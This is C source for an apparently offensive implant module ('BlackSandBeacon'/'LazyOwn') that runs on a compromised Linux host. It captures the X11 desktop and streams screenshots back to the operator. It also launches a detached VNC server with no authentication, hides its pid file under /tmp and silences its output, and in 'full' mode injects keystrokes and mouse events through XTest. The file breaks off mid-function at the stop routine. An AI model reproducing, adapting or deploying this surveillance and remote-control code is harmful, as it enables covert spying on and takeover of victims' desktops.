/*
 * bof/desktop_vnc/bof.c
 *
 * Desktop collection BOF for BlackSandBeacon (Linux ELF, loaded by the
 * RunELF loader). Two capabilities over one entrypoint, both read-only
 * by default so the operator watches the desktop without touching it:
 *
 *   snap [scale] [:display]   one X11 root-window capture, downscaled to
 *                             8-bit grayscale, RLE compressed and base64
 *                             streamed back through BeaconOutput
 *                             (MITRE T1113).
 *   serve [port] [mode]       detached RFB 3.8 view-only VNC server
 *                             (grandchild process) so any VNC client can
 *                             watch the live desktop (MITRE T1021.005).
 *                             mode = view (default) or full (mouse and
 *                             keyboard injection through XTest when the
 *                             library is present).
 *   stop                      terminate the detached server (pid file,
 *                             SIGTERM).
 *
 * Only public libX11 APIs are called (XGetPixel, XDefaultDepth,
 * XGetWindowAttributes), so no libX11 struct layout is assumed. The
 * RunELF loader resolves the loader-table symbols; every other libc and
 * X11 symbol is resolved at runtime with dlsym(RTLD_DEFAULT, ...).
 * Display resolution order: the :display argument, $DISPLAY, then :0.
 *
 * Build: gcc -c -fPIC -nostdlib -m64 -O2 -Wall -Wextra
 *        -I bof/include bof/desktop_vnc/bof.c -o build/bof/desktop_vnc.x64.o
 *
 * License: GNU GPL v3 (educational use).
 */

#include "beacon_api.h"
#include "syscalls.h"

#define DVNC_DEFAULT_SCALE 50
#define DVNC_DEFAULT_PORT 5900
#define DVNC_MAX_B64 (180 * 1024)
#define DVNC_CHUNK 2048
#define DVNC_PID_FILE "/tmp/.lzdskvnc.pid"
#define MSG_NOSIGNAL_FLAG 0x4000
#define RTLD_NOW_GLOBAL 0x102
#define XZ_PIXMAP 2
#define XALL_PLANES 0xFFFFFFFFUL

typedef unsigned int u32;
typedef unsigned short u16;

extern void *dlsym(void *, const char *);
extern void BeaconOutput(int type, const char *data, int len);
extern void BeaconPrintf(int type, const char *fmt, ...);

typedef long (*sock_open_t)(int, int, int);
typedef long (*sock_bind_t)(int, void *, int);
typedef long (*sock_listen_t)(int, int);
typedef long (*sock_accept_t)(int, void *, int *);
typedef long (*sock_send_t)(int, const void *, unsigned long, int);
typedef long (*sock_recv_t)(int, void *, unsigned long, int);
typedef long (*sock_close_t)(int);
typedef u16 (*net_htons_t)(u16);
typedef void *(*mem_alloc_t)(unsigned long);
typedef void (*mem_free_t)(void *);
typedef void *(*lib_open_t)(const char *, int);
typedef void (*io_memset_t)(void *, int, unsigned long);
typedef void *(*io_memcpy_t)(void *, const void *, unsigned long);
typedef unsigned long (*str_len_t)(const char *);
typedef char *(*env_get_t)(const char *);

struct sockaddr_bsb
{
    short family;
    u16 port;
    u32 addr;
    char zero[8];
};

static sock_open_t so_socket;
static sock_bind_t so_bind;
static sock_listen_t so_listen;
static sock_accept_t so_accept;
static sock_send_t so_send;
static sock_recv_t so_recv;
static sock_close_t so_close;
static net_htons_t so_htons;
static mem_alloc_t so_malloc;
static mem_free_t so_free;
static lib_open_t so_dlopen;
static io_memset_t so_memset;
static io_memcpy_t so_memcpy;
static str_len_t so_strlen;
static env_get_t so_getenv;

static void *sym(const char *name)
{
    return dlsym((void *)0, name);
}

static void resolve_libc(void)
{
    so_socket = (sock_open_t)sym("socket");
    so_bind = (sock_bind_t)sym("bind");
    so_listen = (sock_listen_t)sym("listen");
    so_accept = (sock_accept_t)sym("accept");
    so_send = (sock_send_t)sym("send");
    so_recv = (sock_recv_t)sym("recv");
    so_close = (sock_close_t)sym("close");
    so_htons = (net_htons_t)sym("htons");
    so_malloc = (mem_alloc_t)sym("malloc");
    so_free = (mem_free_t)sym("free");
    so_dlopen = (lib_open_t)sym("dlopen");
    so_memset = (io_memset_t)sym("memset");
    so_memcpy = (io_memcpy_t)sym("memcpy");
    so_strlen = (str_len_t)sym("strlen");
    so_getenv = (env_get_t)sym("getenv");
}

typedef struct
{
    void *lib;
    void *x_open_display;
    void *x_close_display;
    void *x_default_root_window;
    void *x_default_screen;
    void *x_default_depth;
    void *x_get_image;
    void *x_destroy_image;
    void *x_get_pixel;
    void *x_get_window_attributes;
    void *x_test_fake_button_event;
    void *x_test_fake_key_event;
} X11Api;

/* XImage holds the image; pixel access goes through the public
 * XGetPixel so no libX11 struct layout is assumed. XWindowAttributes
 * field offsets verified against upstream Xlib: width=8, height=12. */
#define XWA_WIDTH_OFF 8
#define XWA_HEIGHT_OFF 12

static X11Api g_x11;

static void x11_load(void)
{
    X11Api *x = &g_x11;

    x->lib = so_dlopen("libX11.so.6", RTLD_NOW_GLOBAL);
    if (!x->lib)
        x->lib = so_dlopen("libX11.so", RTLD_NOW_GLOBAL);
    if (!x->lib)
        return;
    x->x_open_display = sym("XOpenDisplay");
    x->x_close_display = sym("XCloseDisplay");
    x->x_default_root_window = sym("XDefaultRootWindow");
    x->x_default_screen = sym("XDefaultScreen");
    x->x_default_depth = sym("XDefaultDepth");
    x->x_get_image = sym("XGetImage");
    x->x_destroy_image = sym("XDestroyImage");
    x->x_get_pixel = sym("XGetPixel");
    x->x_get_window_attributes = sym("XGetWindowAttributes");
    x->x_test_fake_button_event = sym("XTestFakeButtonEvent");
    x->x_test_fake_key_event = sym("XTestFakeKeyEvent");
}


static void b64_encode(const unsigned char *src, int len, char *dst, int *out_len)
{
    static const char table[] =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    int i = 0;
    int written = 0;
    while (i + 2 < len && written + 4 < DVNC_MAX_B64)
    {
        u32 triple = ((u32)src[i] << 16) | ((u32)src[i + 1] << 8) | (u32)src[i + 2];
        dst[written++] = table[(triple >> 18) & 0x3F];
        dst[written++] = table[(triple >> 12) & 0x3F];
        dst[written++] = table[(triple >> 6) & 0x3F];
        dst[written++] = table[triple & 0x3F];
        i += 3;
    }
    if (i < len && written + 4 < DVNC_MAX_B64)
    {
        u32 triple = (u32)src[i] << 16;
        int rem = len - i;
        if (rem == 2)
            triple |= (u32)src[i + 1] << 8;
        dst[written++] = table[(triple >> 18) & 0x3F];
        dst[written++] = table[(triple >> 12) & 0x3F];
        dst[written++] = (rem == 2) ? table[(triple >> 6) & 0x3F] : '=';
        dst[written++] = '=';
    }
    dst[written] = '\0';
    *out_len = written;
}

static void emit_b64(const unsigned char *data, int len, const char *header)
{
    char *encoded = (char *)so_malloc((unsigned long)DVNC_MAX_B64 + 16);
    char *chunk = (char *)so_malloc((unsigned long)DVNC_CHUNK + 16);
    int encoded_len = 0;
    int sent = 0;
    if (!encoded || !chunk)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] malloc failed for payload encode\n");
        so_free(encoded);
        so_free(chunk);
        return;
    }
    b64_encode(data, len, encoded, &encoded_len);
    BeaconPrintf(CALLBACK_OUTPUT, "%s b64=%d\n", header, encoded_len);
    while (sent < encoded_len)
    {
        int take = DVNC_CHUNK;
        if (sent + take > encoded_len)
            take = encoded_len - sent;
        so_memcpy(chunk, encoded + sent, (unsigned long)take);
        chunk[take] = '\0';
        BeaconOutput(CALLBACK_OUTPUT, chunk, take);
        sent += take;
    }
    BeaconOutput(CALLBACK_OUTPUT, "\n", 1);
    so_free(encoded);
    so_free(chunk);
}

static int rle_gray(unsigned char *dst, int dst_max, const unsigned char *gray, int count)
{
    int written = 0;
    int i = 0;
    while (i < count && written + 1 < dst_max)
    {
        unsigned char value = gray[i];
        int run = 1;
        while (i + run < count && gray[i + run] == value && run < 255)
            run++;
        dst[written++] = (unsigned char)run;
        dst[written++] = value;
        i += run;
    }
    return written;
}

static void parse_tokens(const char *args, char tokens[8][48], int *token_count)
{
    int index = 0;
    int pos = 0;
    *token_count = 0;
    while (args && args[index] && *token_count < 8)
    {
        while (args[index] == ' ' || args[index] == ',' || args[index] == '\t')
            index++;
        if (!args[index])
            break;
        pos = 0;
        while (args[index] && args[index] != ' ' && args[index] != ',' && args[index] != '\t' && pos < 47)
            tokens[*token_count][pos++] = args[index++];
        tokens[*token_count][pos] = '\0';
        (*token_count)++;
    }
}

static int token_int(const char *token, int fallback)
{
    int value = 0;
    int digits = 0;
    if (!token)
        return fallback;
    while (*token)
    {
        if (*token < '0' || *token > '9')
            return fallback;
        value = value * 10 + (*token - '0');
        digits++;
        token++;
    }
    return digits ? value : fallback;
}

static const char *token_display(const char tokens[8][48], int token_count)
{
    for (int i = 1; i < token_count; i++)
    {
        if (tokens[i][0] == ':' || (tokens[i][0] == 'd' && tokens[i][1] == 'i' && tokens[i][2] == 's'))
            return tokens[i];
    }
    return NULL;
}

static void pick_display(char *display_spec, int size, const char *display_arg)
{
    const char *env;
    unsigned long i;
    if (display_arg)
    {
        if (display_arg[0] == ':')
        {
            for (i = 0; display_arg[i] && i < (unsigned long)size - 1; i++)
                display_spec[i] = display_arg[i];
            display_spec[i] = '\0';
        }
        else
        {
            display_spec[0] = ':';
            for (i = 0; display_arg[i] && i < (unsigned long)size - 2; i++)
                display_spec[i + 1] = display_arg[i];
            display_spec[i + 1] = '\0';
        }
        return;
    }
    env = so_getenv("DISPLAY");
    if (env && env[0] == ':')
    {
        for (i = 0; env[i] && i < (unsigned long)size - 1; i++)
            display_spec[i] = env[i];
        display_spec[i] = '\0';
        return;
    }
    display_spec[0] = ':';
    display_spec[1] = '0';
    display_spec[2] = '\0';
}

typedef struct
{
    void *dpy;
    long root;
    int screen;
    int depth;
    int screen_w;
    int screen_h;
    int frame_w;
    int frame_h;
    int frame_bytes;
    int full_control;
    unsigned short *frame;
    unsigned short *previous;
    int listener;
    char display_spec[64];
} vnc_state_t;

typedef int (*xget_attr_t)(void *, long, void *);
typedef void *(*xget_image_t)(void *, long, int, int, unsigned int, unsigned int, unsigned long, int);
typedef unsigned long (*xget_pixel_t)(void *, int, int);

static int root_geometry(vnc_state_t *st)
{
    /* XWindowAttributes measures 136 bytes upstream; the scratch keeps
     * generous headroom so XGetWindowAttributes never overruns it. */
    long attrs[24];
    so_memset(attrs, 0, sizeof(attrs));
    if (!g_x11.x_get_window_attributes ||
        ((xget_attr_t)g_x11.x_get_window_attributes)(st->dpy, st->root, attrs) == 0)
    {
        return 0;
    }
    st->screen_w = (int)(*(long *)((char *)attrs + XWA_WIDTH_OFF) & 0xFFFF);
    st->screen_h = (int)(*(long *)((char *)attrs + XWA_HEIGHT_OFF) & 0xFFFF);
    return st->screen_w > 0 && st->screen_h > 0;
}

static void gray_from_pixel(unsigned long pixel, int depth, int *r, int *g, int *b)
{
    if (depth == 16)
    {
        *r = ((pixel >> 11) & 0x1F) * 255 / 31;
        *g = ((pixel >> 5) & 0x3F) * 255 / 63;
        *b = (pixel & 0x1F) * 255 / 31;
        return;
    }
    if (depth == 15)
    {
        *r = ((pixel >> 10) & 0x1F) * 255 / 31;
        *g = ((pixel >> 5) & 0x1F) * 255 / 31;
        *b = (pixel & 0x1F) * 255 / 31;
        return;
    }
    if (depth == 24 || depth == 32)
    {
        *b = (int)(pixel & 0xFF);
        *g = (int)((pixel >> 8) & 0xFF);
        *r = (int)((pixel >> 16) & 0xFF);
        return;
    }
    *r = *g = *b = (int)(pixel & 0xFF);
}

static void build_header(char *header, int size, int out_w, int out_h, int scale)
{
    char *cursor = header;
    const char *prefix = "LZDESKTOP1 size=";
    while (*prefix)
        *cursor++ = *prefix++;
    {
        int value = out_w;
        char digits[12];
        int di = 0;
        do
        {
            digits[di++] = (char)('0' + (value % 10));
            value /= 10;
        } while (value);
        while (di--)
            *cursor++ = digits[di];
    }
    *cursor++ = 'x';
    {
        int value = out_h;
        char digits[12];
        int di = 0;
        do
        {
            digits[di++] = (char)('0' + (value % 10));
            value /= 10;
        } while (value);
        while (di--)
            *cursor++ = digits[di];
    }
    {
        const char *mid = " scale=";
        while (*mid)
            *cursor++ = *mid++;
    }
    {
        int value = scale;
        char digits[12];
        int di = 0;
        do
        {
            digits[di++] = (char)('0' + (value % 10));
            value /= 10;
        } while (value);
        while (di--)
            *cursor++ = digits[di];
    }
    {
        const char *tail = " fmt=gray-rle";
        while (*tail)
            *cursor++ = *tail++;
    }
    *cursor = '\0';
    (void)size;
}

static void go_snap(const char *args)
{
    char tokens[8][48];
    int token_count = 0;
    int scale = DVNC_DEFAULT_SCALE;
    const char *display_arg = NULL;
    char display_spec[64];
    vnc_state_t st;
    void *ximage = NULL;
    unsigned char *gray = NULL;
    unsigned char *rle = NULL;
    int out_w = 0;
    int out_h = 0;
    int gray_size = 0;
    int rle_len = 0;
    xget_pixel_t get_pixel;
    xget_image_t get_image;

    resolve_libc();
    parse_tokens(args, tokens, &token_count);
    if (token_count > 1)
        scale = token_int(tokens[1], DVNC_DEFAULT_SCALE);
    display_arg = token_display(tokens, token_count);
    if (scale < 5)
        scale = 5;
    if (scale > 100)
        scale = 100;

    x11_load();
    if (!g_x11.lib || !g_x11.x_open_display || !g_x11.x_get_image || !g_x11.x_destroy_image || !g_x11.x_get_pixel)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] libX11.so.6 not loadable (no X on this host?)\n");
        return;
    }
    pick_display(display_spec, (int)sizeof(display_spec), display_arg);
    st.dpy = ((void *(*)(const char *))g_x11.x_open_display)(display_spec);
    if (!st.dpy)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] cannot open display %s\n", display_spec);
        return;
    }
    st.screen = g_x11.x_default_screen ? (int)((int (*)(void *))g_x11.x_default_screen)(st.dpy) : 0;
    st.root = ((long (*)(void *))g_x11.x_default_root_window)(st.dpy);
    if (!root_geometry(&st))
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] root geometry probe failed\n");
        ((int (*)(void *))g_x11.x_close_display)(st.dpy);
        return;
    }
    st.depth = g_x11.x_default_depth
        ? (int)((int (*)(void *, int))g_x11.x_default_depth)(st.dpy, st.screen)
        : 24;

    get_image = (xget_image_t)g_x11.x_get_image;
    ximage = get_image(st.dpy, st.root, 0, 0, (unsigned int)st.screen_w, (unsigned int)st.screen_h, XALL_PLANES, XZ_PIXMAP);
    if (!ximage)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] XGetImage failed\n");
        ((int (*)(void *))g_x11.x_close_display)(st.dpy);
        return;
    }

    out_w = st.screen_w * scale / 100;
    out_h = st.screen_h * scale / 100;
    if (out_w < 1)
        out_w = 1;
    if (out_h < 1)
        out_h = 1;
    gray_size = out_w * out_h;
    gray = (unsigned char *)so_malloc((unsigned long)gray_size);
    rle = (unsigned char *)so_malloc((unsigned long)gray_size * 2 + 16);
    if (!gray || !rle)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] malloc failed for gray buffers\n");
        so_free(gray);
        so_free(rle);
        ((int (*)(void *))g_x11.x_destroy_image)(ximage);
        ((int (*)(void *))g_x11.x_close_display)(st.dpy);
        return;
    }

    get_pixel = (xget_pixel_t)g_x11.x_get_pixel;
    for (int y = 0; y < out_h; y++)
    {
        int src_y = (y * st.screen_h) / out_h;
        for (int px = 0; px < out_w; px++)
        {
            int src_x = (px * st.screen_w) / out_w;
            unsigned long pixel = get_pixel(ximage, src_x, src_y);
            int r = 0;
            int g = 0;
            int b = 0;
            gray_from_pixel(pixel, st.depth, &r, &g, &b);
            gray[(unsigned long)y * out_w + px] =
                (unsigned char)((r * 299 + g * 587 + b * 114) / 1000);
        }
    }

    rle_len = rle_gray(rle, gray_size * 2, gray, gray_size);
    {
        char header[96];
        build_header(header, (int)sizeof(header), out_w, out_h, scale);
        emit_b64(rle, rle_len, header);
        BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] snap %dx%d d%d (%s) -> %dx%d (rle %d bytes)\n",
                     st.screen_w, st.screen_h, st.depth, display_spec, out_w, out_h, rle_len);
    }

    so_free(gray);
    so_free(rle);
    ((int (*)(void *))g_x11.x_destroy_image)(ximage);
    ((int (*)(void *))g_x11.x_close_display)(st.dpy);
}

static int sock_send_all(int sock, const char *data, int len)
{
    int sent = 0;
    while (sent < len)
    {
        long take = so_send(sock, data + sent, (unsigned long)(len - sent), MSG_NOSIGNAL_FLAG);
        if (take <= 0)
            return 0;
        sent += (int)take;
    }
    return 1;
}

static int sock_recv_fill(int sock, char *buffer, int len)
{
    int got = 0;
    while (got < len)
    {
        long take = so_recv(sock, buffer + got, (unsigned long)(len - got), 0);
        if (take <= 0)
            return 0;
        got += (int)take;
    }
    return 1;
}

static void put_u16(char *dst, int value)
{
    dst[0] = (char)((value >> 8) & 0xFF);
    dst[1] = (char)(value & 0xFF);
}

static void put_u32(char *dst, int value)
{
    dst[0] = (char)((value >> 24) & 0xFF);
    dst[1] = (char)((value >> 16) & 0xFF);
    dst[2] = (char)((value >> 8) & 0xFF);
    dst[3] = (char)(value & 0xFF);
}

static void rfb_handshake(int client, int frame_w, int frame_h)
{
    char buffer[32];
    char name[] = "LazyOwn desktop";

    if (!sock_send_all(client, "RFB 003.008\n", 12))
        syscall1(SYS_exit, 0);
    if (!sock_recv_fill(client, buffer, 12) || buffer[0] != 'R' || buffer[1] != 'F' ||
        buffer[2] != 'B')
        syscall1(SYS_exit, 0);
    buffer[0] = 0x01;
    buffer[1] = 0x01;
    if (!sock_send_all(client, buffer, 2))
        syscall1(SYS_exit, 0);
    if (!sock_recv_fill(client, buffer, 1) || buffer[0] != 0x01)
        syscall1(SYS_exit, 0);
    so_memset(buffer, 0, 4);
    if (!sock_send_all(client, buffer, 4))
        syscall1(SYS_exit, 0);
    if (!sock_recv_fill(client, buffer, 1))
        syscall1(SYS_exit, 0);
    put_u16(buffer, frame_w);
    put_u16(buffer + 2, frame_h);
    buffer[4] = 16;
    buffer[5] = 16;
    buffer[6] = 0;
    buffer[7] = 1;
    put_u16(buffer + 8, 31);
    put_u16(buffer + 10, 63);
    put_u16(buffer + 12, 31);
    buffer[14] = 11;
    buffer[15] = 5;
    buffer[16] = 0;
    buffer[17] = 0;
    buffer[18] = 0;
    buffer[19] = 0;
    if (!sock_send_all(client, buffer, 20))
        syscall1(SYS_exit, 0);
    put_u32(buffer, 15);
    if (!sock_send_all(client, buffer, 4))
        syscall1(SYS_exit, 0);
    if (!sock_send_all(client, name, 15))
        syscall1(SYS_exit, 0);
}

static int rgb565_capture(vnc_state_t *st)
{
    xget_image_t get_image = (xget_image_t)g_x11.x_get_image;
    xget_pixel_t get_pixel = (xget_pixel_t)g_x11.x_get_pixel;
    void *ximage = get_image(st->dpy, st->root, 0, 0,
                             (unsigned int)st->screen_w, (unsigned int)st->screen_h, XALL_PLANES, XZ_PIXMAP);

    if (!ximage)
        return 0;
    for (int y = 0; y < st->frame_h; y++)
    {
        int src_y = (y * st->screen_h) / st->frame_h;
        for (int x = 0; x < st->frame_w; x++)
        {
            int src_x = (x * st->screen_w) / st->frame_w;
            unsigned long pixel = get_pixel(ximage, src_x, src_y);
            int r = 0;
            int g = 0;
            int b = 0;
            gray_from_pixel(pixel, st->depth, &r, &g, &b);
            st->frame[(unsigned long)y * st->frame_w + x] =
                (unsigned short)((((r >> 3) & 0x1F) << 11) | (((g >> 2) & 0x3F) << 5) | ((b >> 3) & 0x1F));
        }
    }
    ((int (*)(void *))g_x11.x_destroy_image)(ximage);
    return 1;
}

static int rows_differ(const unsigned short *a, const unsigned short *b, int words)
{
    for (int i = 0; i < words; i++)
    {
        if (a[i] != b[i])
            return 1;
    }
    return 0;
}

static void send_framebuffer_update(int client, vnc_state_t *st, int incremental)
{
    char *packet;
    int header_len = 16;
    int row_bytes = st->frame_w * 2;
    int first_row = 0;
    int last_row = st->frame_h - 1;
    int rows = 0;

    if (!rgb565_capture(st))
        return;
    if (incremental)
    {
        first_row = st->frame_h;
        last_row = -1;
        for (int y = 0; y < st->frame_h; y++)
        {
            if (rows_differ(st->frame + (unsigned long)y * st->frame_w,
                            st->previous + (unsigned long)y * st->frame_w,
                            st->frame_w))
            {
                if (y < first_row)
                    first_row = y;
                last_row = y;
            }
        }
        if (first_row > last_row)
            return;
    }
    rows = last_row - first_row + 1;

    packet = (char *)so_malloc((unsigned long)header_len + (unsigned long)rows * row_bytes);
    if (!packet)
        return;
    packet[0] = 0x00;
    packet[1] = 0x00;
    put_u16(packet + 2, 1);
    put_u16(packet + 4, 0);
    put_u16(packet + 6, first_row);
    put_u16(packet + 8, st->frame_w);
    put_u16(packet + 10, rows);
    put_u32(packet + 12, 0);
    for (int y = 0; y < rows; y++)
        so_memcpy(packet + header_len + (unsigned long)y * row_bytes,
                  st->frame + (unsigned long)(first_row + y) * st->frame_w,
                  (unsigned long)row_bytes);
    sock_send_all(client, packet, header_len + rows * row_bytes);
    so_free(packet);
    so_memcpy(st->previous, st->frame, (unsigned long)st->frame_bytes);
}

static void rfb_pointer_event(vnc_state_t *st, const char *msg, unsigned char *prev_mask)
{
    int mask = (unsigned char)msg[1];
    int x = (((unsigned char)msg[2]) << 8) | (unsigned char)msg[3];
    int y = (((unsigned char)msg[4]) << 8) | (unsigned char)msg[5];
    typedef int (*fake_button_t)(void *, int, int, long);
    fake_button_t fake = (fake_button_t)g_x11.x_test_fake_button_event;
    static const int buttons[3] = {1, 2, 3};
    static const int bits[3] = {0x01, 0x02, 0x04};

    if (!fake)
        return;
    if (x >= st->frame_w)
        x = st->frame_w - 1;
    if (y >= st->frame_h)
        y = st->frame_h - 1;
    for (int button = 0; button < 3; button++)
    {
        if ((mask & bits[button]) && !(*prev_mask & bits[button]))
            fake(st->dpy, buttons[button], 1, 0);
        else if (!(mask & bits[button]) && (*prev_mask & bits[button]))
            fake(st->dpy, buttons[button], 0, 0);
    }
    if ((mask & 0x08) && !(*prev_mask & 0x08))
    {
        int delta = (signed char)msg[5];
        fake(st->dpy, delta > 0 ? 4 : 5, 1, 0);
        fake(st->dpy, delta > 0 ? 4 : 5, 0, 0);
    }
    *prev_mask = (unsigned char)mask;
}

static void rfb_key_event(vnc_state_t *st, const char *msg)
{
    u32 keysym = ((u32)(unsigned char)msg[4] << 24) |
                 ((u32)(unsigned char)msg[5] << 16) |
                 ((u32)(unsigned char)msg[6] << 8) |
                 (u32)(unsigned char)msg[7];
    u32 keycode = 0;
    typedef int (*fake_key_t)(void *, u32, int, long);
    fake_key_t fake = (fake_key_t)g_x11.x_test_fake_key_event;

    if (!fake || !msg[1])
        return;
    if (keysym >= 0x20 && keysym <= 0x7E)
        keycode = keysym;
    else
    {
        switch (keysym)
        {
        case 0xFF0D:
        case 0xFF08:
        case 0xFF09:
        case 0xFF1B:
        case 0xFF51:
        case 0xFF52:
        case 0xFF53:
        case 0xFF54:
        case 0xFFFF:
        case 0xFFE1:
        case 0xFFE3:
            keycode = keysym;
            break;
        default:
            return;
        }
    }
    fake(st->dpy, keycode, 1, 0);
    fake(st->dpy, keycode, 0, 0);
}

static void serve_client(int client, vnc_state_t *st)
{
    char msg[32];
    int running = 1;
    unsigned char prev_mask = 0;

    rfb_handshake(client, st->frame_w, st->frame_h);
    so_memset(st->previous, 0, (unsigned long)st->frame_bytes);
    while (running)
    {
        long take = so_recv(client, msg, 1, 0);
        if (take <= 0)
            break;
        switch (msg[0])
        {
        case 0:
            running = sock_recv_fill(client, msg, 19);
            break;
        case 2:
        {
            int count = 0;
            if (!sock_recv_fill(client, msg, 3))
            {
                running = 0;
                break;
            }
            count = (((unsigned char)msg[1]) << 8) | (unsigned char)msg[2];
            while (count-- > 0)
            {
                if (!sock_recv_fill(client, msg, 4))
                {
                    running = 0;
                    break;
                }
            }
            break;
        }
        case 3:
            if (sock_recv_fill(client, msg, 9))
                send_framebuffer_update(client, st, msg[1] ? 1 : 0);
            else
                running = 0;
            break;
        case 4:
            if (sock_recv_fill(client, msg, 7) && st->full_control)
                rfb_key_event(st, msg);
            break;
        case 5:
            if (sock_recv_fill(client, msg, 5) && st->full_control)
                rfb_pointer_event(st, msg, &prev_mask);
            break;
        case 6:
            running = sock_recv_fill(client, msg, 7);
            break;
        default:
            running = 0;
            break;
        }
    }
    so_close(client);
}

static void vnc_server_loop(vnc_state_t *st)
{
    struct sockaddr_bsb peer;
    int peer_len;
    while (1)
    {
        peer_len = (int)sizeof(peer);
        long client = so_accept(st->listener, (void *)&peer, &peer_len);
        if (client < 0)
            continue;
        serve_client((int)client, st);
    }
}

static void go_serve(const char *args)
{
    char tokens[8][48];
    int token_count = 0;
    int port = DVNC_DEFAULT_PORT;
    int full_control = 0;
    const char *display_arg = NULL;
    char display_spec[64];
    void *dpy = NULL;
    vnc_state_t probe;
    vnc_state_t *st = NULL;
    struct sockaddr_bsb local;
    long sock;
    long child;

    resolve_libc();
    parse_tokens(args, tokens, &token_count);
    if (token_count > 1)
        port = token_int(tokens[1], DVNC_DEFAULT_PORT);
    if (token_count > 2 && (tokens[2][0] == 'f' || tokens[2][0] == 'F'))
        full_control = 1;
    display_arg = token_display(tokens, token_count);
    if (port <= 0 || port > 65535)
        port = DVNC_DEFAULT_PORT;

    x11_load();
    if (!g_x11.lib || !g_x11.x_open_display || !g_x11.x_get_image || !g_x11.x_destroy_image || !g_x11.x_get_pixel)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] libX11.so.6 not loadable (no X on this host?)\n");
        return;
    }
    pick_display(display_spec, (int)sizeof(display_spec), display_arg);
    dpy = ((void *(*)(const char *))g_x11.x_open_display)(display_spec);
    if (!dpy)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] cannot open display %s\n", display_spec);
        return;
    }
    so_memset(&probe, 0, sizeof(probe));
    probe.dpy = dpy;
    probe.screen = g_x11.x_default_screen ? (int)((int (*)(void *))g_x11.x_default_screen)(dpy) : 0;
    probe.root = ((long (*)(void *))g_x11.x_default_root_window)(dpy);
    if (!root_geometry(&probe))
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] root geometry probe failed\n");
        ((int (*)(void *))g_x11.x_close_display)(dpy);
        return;
    }
    probe.depth = g_x11.x_default_depth
        ? (int)((int (*)(void *, int))g_x11.x_default_depth)(dpy, probe.screen)
        : 24;

    sock = so_socket(2, 1, 0);
    if (sock < 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] socket failed\n");
        ((int (*)(void *))g_x11.x_close_display)(dpy);
        return;
    }
    so_memset(&local, 0, (unsigned long)sizeof(local));
    local.family = 2;
    local.addr = 0;
    local.port = so_htons((u16)port);
    if (so_bind((int)sock, &local, (int)sizeof(local)) != 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] bind :%d failed (in use or denied)\n", port);
        so_close((int)sock);
        ((int (*)(void *))g_x11.x_close_display)(dpy);
        return;
    }
    if (so_listen((int)sock, 1) != 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] listen failed\n");
        so_close((int)sock);
        ((int (*)(void *))g_x11.x_close_display)(dpy);
        return;
    }

    st = (vnc_state_t *)so_malloc(sizeof(vnc_state_t));
    if (!st)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] malloc failed for state\n");
        so_close((int)sock);
        ((int (*)(void *))g_x11.x_close_display)(dpy);
        return;
    }
    *st = probe;
    st->listener = (int)sock;
    st->full_control = full_control;
    st->frame_w = st->screen_w / 2;
    st->frame_h = st->screen_h / 2;
    if (st->frame_w < 64)
        st->frame_w = 64;
    if (st->frame_h < 64)
        st->frame_h = 64;
    st->frame_bytes = st->frame_w * st->frame_h * 2;
    st->frame = (unsigned short *)so_malloc((unsigned long)st->frame_bytes);
    st->previous = (unsigned short *)so_malloc((unsigned long)st->frame_bytes);
    if (!st->frame || !st->previous)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] malloc failed for frame buffers\n");
        so_free(st->frame);
        so_free(st->previous);
        so_free(st);
        so_close((int)sock);
        ((int (*)(void *))g_x11.x_close_display)(dpy);
        return;
    }
    for (int i = 0; display_spec[i] && i < 63; i++)
        st->display_spec[i] = display_spec[i];

    child = syscall0(SYS_fork);
    if (child == 0)
    {
        long pid = syscall0(SYS_getpid);
        char pid_text[16];
        char digits[12];
        int di = 0;
        int fd;
        if (pid == 0)
            pid_text[di++] = '0';
        while (pid > 0)
        {
            digits[di++] = (char)('0' + (pid % 10));
            pid /= 10;
        }
        for (int i = 0; i < di; i++)
            pid_text[i] = digits[di - 1 - i];
        pid_text[di++] = '\n';
        pid_text[di] = '\0';
        fd = (int)syscall4(SYS_openat, AT_FDCWD, (long)DVNC_PID_FILE, 0x241, 0644);
        if (fd >= 0)
        {
            syscall3(SYS_write, fd, (long)pid_text, (long)so_strlen(pid_text));
            syscall1(SYS_close, fd);
        }
        {
            long null_fd = syscall4(SYS_openat, AT_FDCWD, (long)"/dev/null", 0x241, 0644);
            if (null_fd >= 0)
            {
                syscall2(SYS_dup2, null_fd, 0);
                syscall2(SYS_dup2, null_fd, 1);
                syscall2(SYS_dup2, null_fd, 2);
                if (null_fd > 2)
                    syscall1(SYS_close, null_fd);
            }
        }
        st->dpy = ((void *(*)(const char *))g_x11.x_open_display)(st->display_spec);
        if (!st->dpy)
            syscall1(SYS_exit, 1);
        st->root = ((long (*)(void *))g_x11.x_default_root_window)(st->dpy);
        vnc_server_loop(st);
        syscall1(SYS_exit, 0);
    }
    if (child < 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] fork failed\n");
        so_free(st->frame);
        so_free(st->previous);
        so_free(st);
        so_close((int)sock);
        ((int (*)(void *))g_x11.x_close_display)(dpy);
        return;
    }

    so_free(st->frame);
    so_free(st->previous);
    so_free(st);
    so_close((int)sock);
    ((int (*)(void *))g_x11.x_close_display)(dpy);
    BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] RFB serving :%d as %s (%dx%d frame, pid file %s)\n",
                 port, full_control ? "full" : "view-only", probe.screen_w / 2, probe.screen_h / 2, DVNC_PID_FILE);
    BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] connect: vncviewer <rhost>:%d | stop: bof_run desktop_vnc_linux <beacon> stop\n", port);
}

static void go_stop(void)
{
    char buffer[32];
